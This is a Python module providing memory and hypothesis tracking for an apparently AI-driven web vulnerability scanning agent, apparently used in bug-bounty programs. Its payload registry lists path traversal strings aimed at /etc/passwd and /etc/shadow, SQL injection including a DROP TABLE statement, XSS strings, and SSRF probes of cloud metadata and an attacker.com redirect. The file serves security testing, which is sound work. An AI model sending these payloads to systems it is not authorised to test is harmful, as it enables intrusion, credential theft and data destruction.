"""
Agent Memory - Tracks what the agent has discovered and tried.

Enables intelligent decision-making by avoiding duplicate work and
building on previous discoveries.
"""
import hashlib
import json
import logging
from dataclasses import dataclass, field
from datetime import datetime, timezone
from typing import Any, Dict, List, Optional, Set
from enum import Enum

logger = logging.getLogger(__name__)


class ActionType(str, Enum):
    """Types of actions an agent can take."""
    NAVIGATE = "navigate"
    CLICK = "click"
    TYPE = "type"
    SCREENSHOT = "screenshot"
    CLI_TOOL = "cli_tool"
    DEPLOY = "deploy"
    ANALYZE = "analyze"
    RESEARCH = "research"


@dataclass
class Action:
    """Record of an action taken by the agent."""
    type: ActionType
    target: str  # URL, element selector, tool name, etc.
    params: Dict[str, Any] = field(default_factory=dict)
    timestamp: datetime = field(default_factory=lambda: datetime.now(timezone.utc))
    result_hash: Optional[str] = None  # Hash of result for deduplication

    def to_dict(self) -> Dict:
        return {
            "type": self.type.value,
            "target": self.target,
            "params": self.params,
            "timestamp": self.timestamp.isoformat(),
            "result_hash": self.result_hash
        }


@dataclass
class Discovery:
    """Something the agent discovered about the target."""
    type: str  # "url", "endpoint", "parameter", "form", "api", "vulnerability"
    value: str
    context: Dict[str, Any] = field(default_factory=dict)
    confidence: float = 1.0  # 0-1, how confident we are this is real
    timestamp: datetime = field(default_factory=lambda: datetime.now(timezone.utc))

    def to_dict(self) -> Dict:
        return {
            "type": self.type,
            "value": self.value,
            "context": self.context,
            "confidence": self.confidence,
            "timestamp": self.timestamp.isoformat()
        }


@dataclass
class PotentialFinding:
    """A potential vulnerability discovered by the agent."""
    title: str
    vulnerability_type: str  # XSS, SQLi, IDOR, etc.
    location: str
    evidence: Dict[str, Any]
    severity: str = "medium"
    confidence: float = 0.5
    timestamp: datetime = field(default_factory=lambda: datetime.now(timezone.utc))

    def to_dict(self) -> Dict:
        return {
            "title": self.title,
            "vulnerability_type": self.vulnerability_type,
            "location": self.location,
            "evidence": self.evidence,
            "severity": self.severity,
            "confidence": self.confidence,
            "timestamp": self.timestamp.isoformat()
        }


# ---------------------------------------------------------------------------
# Vulnerability Technique Registry — exhaustive payloads per vuln class
# ---------------------------------------------------------------------------

VULN_TECHNIQUE_REGISTRY: Dict[str, Dict[str, List[str]]] = {
    "path_traversal": {
        "url_path_depth2": ["../../etc/passwd", "../../etc/shadow", "../../windows/win.ini"],
        "url_path_depth3": ["../../../etc/passwd", "../../../etc/shadow"],
        "url_path_depth4": ["../../../../etc/passwd", "../../../../etc/shadow"],
        "url_path_depth5": ["../../../../../etc/passwd"],
        "url_encoded_single": ["..%2F..%2Fetc%2Fpasswd", "..%2F..%2F..%2Fetc%2Fpasswd"],
        "url_encoded_double": ["..%252F..%252Fetc%252Fpasswd", "..%252F..%252F..%252Fetc%252Fpasswd"],
        "null_byte": ["../../etc/passwd%00", "../../etc/passwd%00.jpg", "../../etc/passwd%00.html"],
        "filter_bypass_dotdot": ["....//....//etc/passwd", "....//....//....//etc/passwd"],
        "filter_bypass_semicolon": ["..;/..;/etc/passwd", "..;/..;/..;/etc/passwd"],
        "filter_bypass_backslash": ["..\\..\\etc\\passwd", "..\\..\\..\\etc\\passwd"],
        "absolute_path": ["/etc/passwd", "/etc/shadow", "/proc/self/environ"],
        "windows_variants": ["..\\..\\windows\\win.ini", "..%5C..%5Cwindows%5Cwin.ini"],
    },
    "sqli": {
        "error_based": ["' OR 1=1--", "\" OR 1=1--", "' UNION SELECT NULL--", "1' AND 1=CONVERT(int,(SELECT @@version))--"],
        "union_select": ["' UNION SELECT 1,2,3--", "' UNION SELECT NULL,NULL,NULL--", "' UNION ALL SELECT 1,@@version,3--"],
        "blind_boolean": ["' AND 1=1--", "' AND 1=2--", "' OR 'a'='a", "' OR 'a'='b"],
        "blind_time": ["' AND SLEEP(5)--", "'; WAITFOR DELAY '0:0:5'--", "' AND pg_sleep(5)--"],
        "stacked": ["'; DROP TABLE test--", "'; SELECT pg_sleep(5)--"],
    },
    "xss": {
        "reflected_basic": ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>"],
        "reflected_encoded": ["%3Cscript%3Ealert(1)%3C/script%3E", "&#x3C;script&#x3E;alert(1)"],
        "attribute_injection": ["\" onmouseover=\"alert(1)\"", "' onfocus='alert(1)' autofocus='"],
        "dom_based": ["javascript:alert(1)", "#<script>alert(1)</script>"],
        "filter_bypass": ["<scr<script>ipt>alert(1)</scr</script>ipt>", "<SCRIPT>alert(1)</SCRIPT>", "<img/src=x onerror=alert(1)>"],
    },
    "ssrf": {
        "localhost": ["http://127.0.0.1", "http://localhost", "http://[::1]"],
        "metadata": ["http://169.254.169.254/latest/meta-data/", "http://metadata.google.internal/"],
        "bypass_dns": ["http://0x7f000001", "http://2130706433", "http://017700000001"],
        "bypass_redirect": ["http://attacker.com/redirect?url=http://127.0.0.1"],
    },
    "idor": {
        "sequential_id": ["1", "2", "0", "-1", "999999"],
        "uuid_swap": ["00000000-0000-0000-0000-000000000000"],
        "param_pollution": ["id=1&id=2", "id[]=1&id[]=2"],
    },
}


@dataclass
class Hypothesis:
    """A testable hypothesis about a vulnerability."""

    id: str                           # e.g. "h-pt-001"
    vuln_class: str                   # "path_traversal", "sqli", "xss", etc.
    target_url: str                   # "/personalities/{path}"
    status: str = "untested"          # "untested"/"testing"/"disproved"/"confirmed"
    techniques_tried: List[str] = field(default_factory=list)
    techniques_remaining: List[str] = field(default_factory=list)
    evidence: List[Dict[str, Any]] = field(default_factory=list)
    created_at: str = field(default_factory=lambda: datetime.now(timezone.utc).isoformat())

    def to_dict(self) -> Dict:
        return {
            "id": self.id,
            "vuln_class": self.vuln_class,
            "target_url": self.target_url,
            "status": self.status,
            "tried": len(self.techniques_tried),
            "remaining": len(self.techniques_remaining),
            "evidence_count": len(self.evidence),
        }


class HypothesisTracker:
    """Track vulnerability hypotheses and technique coverage across the run."""

    def __init__(self) -> None:
        self._hypotheses: Dict[str, Hypothesis] = {}  # id -> Hypothesis
        self._counter = 0

    def create(self, vuln_class: str, target_url: str) -> Hypothesis:
        """Create a hypothesis and auto-populate techniques from the registry."""
        self._counter += 1
        prefix = vuln_class[:2]
        hyp_id = f"h-{prefix}-{self._counter:03d}"

        # Flatten all techniques for this vuln class from the registry
        techniques: List[str] = []
        registry = VULN_TECHNIQUE_REGISTRY.get(vuln_class, {})
        for category, payloads in registry.items():
            for payload in payloads:
                techniques.append(f"{category}:{payload}")

        hyp = Hypothesis(
            id=hyp_id,
            vuln_class=vuln_class,
            target_url=target_url,
            techniques_remaining=techniques,
        )
        self._hypotheses[hyp_id] = hyp
        logger.info("Created hypothesis %s: %s on %s (%d techniques)", hyp_id, vuln_class, target_url, len(techniques))
        return hyp

    def get(self, hyp_id: str) -> Optional[Hypothesis]:
        return self._hypotheses.get(hyp_id)

    def find_by_target(self, vuln_class: str, target_url: str) -> Optional[Hypothesis]:
        """Find existing hypothesis for this vuln class + target combo."""
        for h in self._hypotheses.values():
            if h.vuln_class == vuln_class and h.target_url == target_url:
                return h
        return None

    def record_attempt(
        self,
        hyp_id: str,
        technique: str,
        status_code: Optional[int] = None,
        body_snippet: str = "",
        success: bool = False,
    ) -> None:
        """Record a technique attempt against a hypothesis."""
        hyp = self._hypotheses.get(hyp_id)
        if not hyp:
            return

        hyp.techniques_tried.append(technique)
        # Remove from remaining if present
        hyp.techniques_remaining = [t for t in hyp.techniques_remaining if t != technique]

        hyp.evidence.append({
            "technique": technique,
            "status_code": status_code,
            "body_snippet": body_snippet[:200],
            "success": success,
        })

        if success:
            hyp.status = "confirmed"
        elif not hyp.techniques_remaining:
            hyp.status = "disproved"
        else:
            hyp.status = "testing"

    def get_coverage_summary(self) -> str:
        """Get a human-readable summary of hypothesis coverage."""
        parts = []
        for h in self._hypotheses.values():
            total = len(h.techniques_tried) + len(h.techniques_remaining)
            tried = len(h.techniques_tried)
            status = h.status.upper()
            parts.append(f"{h.vuln_class} {h.target_url}: {tried}/{total} techniques ({status})")
            if h.techniques_remaining:
                next_tech = h.techniques_remaining[0]
                parts.append(f"  Next: {next_tech}")
        return "\n".join(parts) if parts else ""

    def get_next_technique(self, hyp_id: str) -> Optional[str]:
        """Get the next untried technique for a hypothesis."""
        hyp = self._hypotheses.get(hyp_id)
        if not hyp or not hyp.techniques_remaining:
            return None
        return hyp.techniques_remaining[0]

    def get_next_untried_technique(self) -> Optional[Dict[str, Any]]:
        """Get the next untried technique across all active hypotheses.

        Returns a dict with vuln_class, target_url, technique, tried, total
        for the hypothesis with the most remaining techniques.
        """
        best = None
        for h in self._hypotheses.values():
            if h.status in ("confirmed", "disproved"):
                continue
            if not h.techniques_remaining:
                continue
            total = len(h.techniques_tried) + len(h.techniques_remaining)
            if best is None or len(h.techniques_remaining) > best["remaining"]:
                best = {
                    "vuln_class": h.vuln_class,
                    "target_url": h.target_url,
                    "technique": h.techniques_remaining[0],
                    "tried": len(h.techniques_tried),
                    "total": total,
                    "remaining": len(h.techniques_remaining),
                }
        return best

    def get_untested_endpoints(self, max_items: int = 10) -> List[Dict]:
        """Get endpoints with lowest technique coverage, prioritized for testing.

        Returns list of {target_url, vuln_class, tried, total, coverage_pct}.
        """
        items = []
        for h in self._hypotheses.values():
            if h.status in ("confirmed", "disproved"):
                continue
            total = len(h.techniques_tried) + len(h.techniques_remaining)
            if total == 0:
                continue
            coverage_pct = len(h.techniques_tried) / total * 100
            items.append({
                "target_url": h.target_url,
                "vuln_class": h.vuln_class,
                "tried": len(h.techniques_tried),
                "total": total,
                "coverage_pct": round(coverage_pct, 1),
                "remaining": len(h.techniques_remaining),
            })
        # Sort by coverage % ascending (least tested first)
        items.sort(key=lambda x: x["coverage_pct"])
        return items[:max_items]

    def get_diminishing_returns(self, threshold: float = 80.0) -> List[Dict]:
        """Get endpoints that are well-tested with no findings — move on from these.

        Returns list of {target_url, vuln_class, tried, total, coverage_pct}.
        """
        items = []
        for h in self._hypotheses.values():
            if h.status == "confirmed":
                continue  # Already found something, don't skip
            total = len(h.techniques_tried) + len(h.techniques_remaining)
            if total == 0:
                continue
            coverage_pct = len(h.techniques_tried) / total * 100
            if coverage_pct >= threshold:
                items.append({
                    "target_url": h.target_url,
                    "vuln_class": h.vuln_class,
                    "tried": len(h.techniques_tried),
                    "total": total,
                    "coverage_pct": round(coverage_pct, 1),
                })
        return items

    def all_hypotheses(self) -> List[Hypothesis]:
        return list(self._hypotheses.values())


class AgentMemory:
    """
    What the agent knows about the target.

    Tracks:
    - Discovered URLs, endpoints, parameters
    - Potential vulnerabilities found
    - Actions already tried (to avoid repeating)
    - Shared knowledge from other agents (via swarm manager)
    """

    def __init__(self, program_id: str, agent_id: str, max_history: int = 1000):
        self.program_id = program_id
        self.agent_id = agent_id
        self.max_history = max_history

        # Discovered information
        self.discovered_urls: Set[str] = set()
        self.discovered_endpoints: Dict[str, Dict] = {}  # path -> {method, params, response_type}
        self.discovered_params: Dict[str, List[str]] = {}  # url -> [param_names]
        self.discovered_forms: List[Dict] = []
        self.discovered_apis: List[Dict] = []

        # Potential findings
        self.potential_findings: List[PotentialFinding] = []

        # Actions taken (for deduplication)
        self.actions: List[Action] = []
        self._action_hashes: Set[str] = set()

        # Shared knowledge from other agents
        self._shared_discoveries: List[Discovery] = []

        # Web research results
        self.research_results: List[Dict] = []
        self._research_queries: Set[str] = set()

    def _hash_action(self, action_type: ActionType, target: str, params: Dict) -> str:
        """Create unique hash for an action to detect duplicates."""
        key = f"{action_type.value}:{target}:{json.dumps(params, sort_keys=True)}"
        return hashlib.sha256(key.encode()).hexdigest()[:16]

    def has_tried(self, action_type: ActionType, target: str, params: Dict = None) -> bool:
        """Check if we've already tried this action."""
        params = params or {}
        action_hash = self._hash_action(action_type, target, params)
        return action_hash in self._action_hashes

    def record_action(self, action_type: ActionType, target: str, params: Dict = None, result: Any = None):
        """Record an action we took."""
        params = params or {}
        action_hash = self._hash_action(action_type, target, params)

        if action_hash in self._action_hashes:
            return  # Already recorded

        result_hash = None
        if result:
            result_str = json.dumps(result, sort_keys=True) if isinstance(result, dict) else str(result)
            result_hash = hashlib.sha256(result_str.encode()).hexdigest()[:16]

        action = Action(
            type=action_type,
            target=target,
            params=params,
            result_hash=result_hash
        )

        self.actions.append(action)
        self._action_hashes.add(action_hash)

        # Trim old actions if over limit
        if len(self.actions) > self.max_history:
            removed = self.actions.pop(0)
            old_hash = self._hash_action(removed.type, removed.target, removed.params)
            self._action_hashes.discard(old_hash)

    def record_discovery(self, discovery_type: str, value: str, context: Dict = None, confidence: float = 1.0):
        """Record something we discovered about the target."""
        context = context or {}

        if discovery_type == "url":
            self.discovered_urls.add(value)
        elif discovery_type == "endpoint":
            self.discovered_endpoints[value] = context
        elif discovery_type == "parameter":
            url = context.get("url", "unknown")
            if url not in self.discovered_params:
                self.discovered_params[url] = []
            if value not in self.discovered_params[url]:
                self.discovered_params[url].append(value)
        elif discovery_type == "form":
            self.discovered_forms.append({"action": value, **context})
        elif discovery_type == "api":
            self.discovered_apis.append({"endpoint": value, **context})

        logger.debug(f"Agent {self.agent_id} discovered {discovery_type}: {value}")

    def record_potential_finding(
        self,
        title: str,
        vulnerability_type: str,
        location: str,
        evidence: Dict,
        severity: str = "medium",
        confidence: float = 0.5
    ):
        """Record a potential vulnerability we found."""
        finding = PotentialFinding(
            title=title,
            vulnerability_type=vulnerability_type,
            location=location,
            evidence=evidence,
            severity=severity,
            confidence=confidence
        )
        self.potential_findings.append(finding)
        logger.info(f"Agent {self.agent_id} found potential {vulnerability_type} at {location}")

    def add_shared_discovery(
        self,
        discovery: Discovery = None,
        discovery_type: str = None,
        discovery_value: str = None,
        context: Dict = None,
        from_agent: str = None,
        from_role: str = None
    ):
        """Add discovery from another agent (via swarm manager)."""
        if discovery:
            self._shared_discoveries.append(discovery)
        elif discovery_type and discovery_value:
            # Create discovery from parameters
            disc = Discovery(
                type=discovery_type,
                value=discovery_value,
                context={
                    **(context or {}),
                    "from_agent": from_agent,
                    "from_role": from_role
                }
            )
            self._shared_discoveries.append(disc)

            # Also add to our own discoveries
            self.record_discovery(discovery_type, discovery_value, context)

    def record_research(self, query: str, result: Dict):
        """Record web research results."""
        self._research_queries.add(query.lower().strip())
        self.research_results.append({"query": query, **result})
        logger.debug(f"Agent {self.agent_id} recorded research: {query}")

    def has_researched(self, query: str) -> bool:
        """Check if we've already researched this query."""
        return query.lower().strip() in self._research_queries

    def get_research_summary(self, max_chars: int = 1000) -> str:
        """Get summary of web research results."""
        if not self.research_results:
            return ""
        parts = []
        char_count = 0
        for r in self.research_results:
            if char_count > max_chars:
                break
            vulns = r.get("vulns_found", [])
            endpoints = r.get("endpoints_found", [])
            line = f"- {r['query']}: {len(vulns)} vuln types, {len(endpoints)} endpoints"
            parts.append(line)
            char_count += len(line)
        return "\n".join(parts)

    def get_shared_discoveries_summary(self, max_items: int = 20) -> str:
        """Get summary of discoveries shared by other agents."""
        if not self._shared_discoveries:
            return ""

        summary_parts = []
        by_type: Dict[str, List[str]] = {}

        for disc in self._shared_discoveries[-50:]:  # Recent 50
            disc_type = disc.type
            if disc_type not in by_type:
                by_type[disc_type] = []
            by_type[disc_type].append(disc.value)

        for disc_type, values in by_type.items():
            unique_values = list(set(values))[:max_items]
            summary_parts.append(f"- {disc_type}s ({len(values)}): {', '.join(unique_values[:5])}")

        return "\n".join(summary_parts) if summary_parts else ""

    def get_unexplored_urls(self) -> List[str]:
        """Get URLs we discovered but haven't fully explored."""
        explored = set()
        for action in self.actions:
            if action.type == ActionType.NAVIGATE:
                explored.add(action.target)
        return [url for url in self.discovered_urls if url not in explored]

    def get_untested_params(self) -> List[Dict]:
        """Get parameters we discovered but haven't tested for vulnerabilities."""
        tested = set()
        for action in self.actions:
            if action.type == ActionType.CLI_TOOL and "param" in action.params:
                tested.add(f"{action.params.get('url')}:{action.params.get('param')}")

        untested = []
        for url, params in self.discovered_params.items():
            for param in params:
                key = f"{url}:{param}"
                if key not in tested:
                    untested.append({"url": url, "param": param})
        return untested

    def summarize(self, max_items: int = 20) -> str:
        """Generate a summary for the LLM to understand current state."""
        summary_parts = []

        # URLs discovered
        if self.discovered_urls:
            urls_list = list(self.discovered_urls)[:max_items]
            summary_parts.append(f"URLs discovered ({len(self.discovered_urls)} total): {', '.join(urls_list)}")

        # Endpoints
        if self.discovered_endpoints:
            endpoints = list(self.discovered_endpoints.keys())[:max_items]
            summary_parts.append(f"Endpoints found ({len(self.discovered_endpoints)} total): {', '.join(endpoints)}")

        # Parameters
        total_params = sum(len(p) for p in self.discovered_params.values())
        if total_params > 0:
            summary_parts.append(f"Parameters found: {total_params} across {len(self.discovered_params)} URLs")

        # Forms
        if self.discovered_forms:
            summary_parts.append(f"Forms found: {len(self.discovered_forms)}")

        # APIs
        if self.discovered_apis:
            summary_parts.append(f"API endpoints found: {len(self.discovered_apis)}")

        # Potential findings
        if self.potential_findings:
            findings_summary = [f"{f.vulnerability_type} at {f.location}" for f in self.potential_findings[:5]]
            summary_parts.append(f"Potential findings ({len(self.potential_findings)}): {', '.join(findings_summary)}")

        # Actions taken
        recent_actions = self.actions[-10:]
        if recent_actions:
            actions_summary = [f"{a.type.value}:{a.target[:50]}" for a in recent_actions]
            summary_parts.append(f"Recent actions: {', '.join(actions_summary)}")

        return "\n".join(summary_parts) if summary_parts else "No discoveries yet."

    def get_context_for_llm(self) -> Dict:
        """Get structured context for LLM decision making."""
        return {
            "discovered_urls_count": len(self.discovered_urls),
            "discovered_endpoints_count": len(self.discovered_endpoints),
            "discovered_params_count": sum(len(p) for p in self.discovered_params.values()),
            "discovered_forms_count": len(self.discovered_forms),
            "discovered_apis_count": len(self.discovered_apis),
            "potential_findings_count": len(self.potential_findings),
            "actions_taken_count": len(self.actions),
            "unexplored_urls": self.get_unexplored_urls()[:10],
            "untested_params": self.get_untested_params()[:10],
            "recent_actions": [a.to_dict() for a in self.actions[-5:]],
            "summary": self.summarize()
        }

    def to_dict(self) -> Dict:
        """Serialize memory for persistence."""
        return {
            "program_id": self.program_id,
            "agent_id": self.agent_id,
            "discovered_urls": list(self.discovered_urls),
            "discovered_endpoints": self.discovered_endpoints,
            "discovered_params": self.discovered_params,
            "discovered_forms": self.discovered_forms,
            "discovered_apis": self.discovered_apis,
            "potential_findings": [f.to_dict() for f in self.potential_findings],
            "actions": [a.to_dict() for a in self.actions[-100:]],  # Only keep recent for serialization
        }

    # ── Failure tracking (Adaptive Learning Phase 2) ──

    def record_failure(self, endpoint: str, failure_class: str, technique_id: str = "") -> None:
        """Record a classified failure for an endpoint."""
        if not hasattr(self, "_failure_log"):
            self._failure_log: Dict[str, List[Dict]] = {}
        if endpoint not in self._failure_log:
            self._failure_log[endpoint] = []
        self._failure_log[endpoint].append({
            "failure_class": failure_class,
            "technique_id": technique_id,
            "timestamp": datetime.now(timezone.utc).isoformat(),
        })

    def get_failure_count(self, endpoint: str) -> int:
        """Get total failure count for an endpoint."""
        if not hasattr(self, "_failure_log"):
            return 0
        return len(self._failure_log.get(endpoint, []))

    def get_failure_classes_for_endpoint(self, endpoint: str) -> Dict[str, int]:
        """Get failure class distribution for an endpoint."""
        if not hasattr(self, "_failure_log"):
            return {}
        counts: Dict[str, int] = {}
        for entry in self._failure_log.get(endpoint, []):
            cls = entry.get("failure_class", "UNKNOWN")
            counts[cls] = counts.get(cls, 0) + 1
        return counts

    def is_endpoint_hardened(self, endpoint: str, threshold: int = 5) -> bool:
        """Check if an endpoint appears hardened (many failures, diverse classes)."""
        count = self.get_failure_count(endpoint)
        classes = self.get_failure_classes_for_endpoint(endpoint)
        return count >= threshold and len(classes) >= 2

    @classmethod
    def from_dict(cls, data: Dict) -> "AgentMemory":
        """Deserialize memory from persistence."""
        memory = cls(
            program_id=data["program_id"],
            agent_id=data["agent_id"]
        )
        memory.discovered_urls = set(data.get("discovered_urls", []))
        memory.discovered_endpoints = data.get("discovered_endpoints", {})
        memory.discovered_params = data.get("discovered_params", {})
        memory.discovered_forms = data.get("discovered_forms", [])
        memory.discovered_apis = data.get("discovered_apis", [])
        # Potential findings and actions would need proper deserialization
        return memory
